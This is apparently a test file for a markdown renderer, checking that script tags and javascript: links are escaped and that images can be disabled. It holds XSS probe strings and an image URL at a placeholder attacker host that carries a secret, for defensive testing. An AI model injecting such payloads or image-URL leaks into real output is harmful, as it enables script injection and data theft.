// Safety: raw HTML must be escaped, never live.
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseFragment } from 'parse5';
import { render } from '../src/index.js';
import { elements, attr } from './lib.js';

test('a raw <script> tag is escaped', () => {
  const html = render('<script>alert(1)</script>');
  assert.ok(!/<script/i.test(html), html);
  assert.equal(elements(parseFragment(html)).filter((e) => e.tagName === 'script').length, 0);
});

test('a raw <a href="javascript:..."> tag is escaped', () => {
  const html = render('<a href="javascript:alert(1)">x</a>');
  const els = elements(parseFragment(html));
  assert.equal(els.filter((e) => e.tagName === 'a').length, 0, html);
  assert.ok(!els.some((e) => /^\s*javascript:/i.test(attr(e, 'href') ?? '')), html);
});

test('markdown link syntax with a javascript: URL gets no live href', () => {
  const html = render('[x](javascript:alert(1))');
  const els = elements(parseFragment(html));
  assert.ok(!els.some((e) => /^\s*javascript:/i.test(attr(e, 'href') ?? '')), html);
});

// Opt-in: render(md, { images: false }) turns image syntax into plain text, so a rendered answer
// cannot leak data through an image URL.
test('images can be disabled', () => {
  // With images off the syntax becomes an ordinary link. A link is only fetched if a person
  // clicks it, so nothing loads automatically; the check is that no <img> is emitted.
  const html = render('![x](https://evil.example/q?s=SECRET)', { images: false });
  assert.ok(!/<img/i.test(html), html);
  assert.ok(render('![x](https://evil.example/a.png)').includes('<img'), 'default still renders images');
});
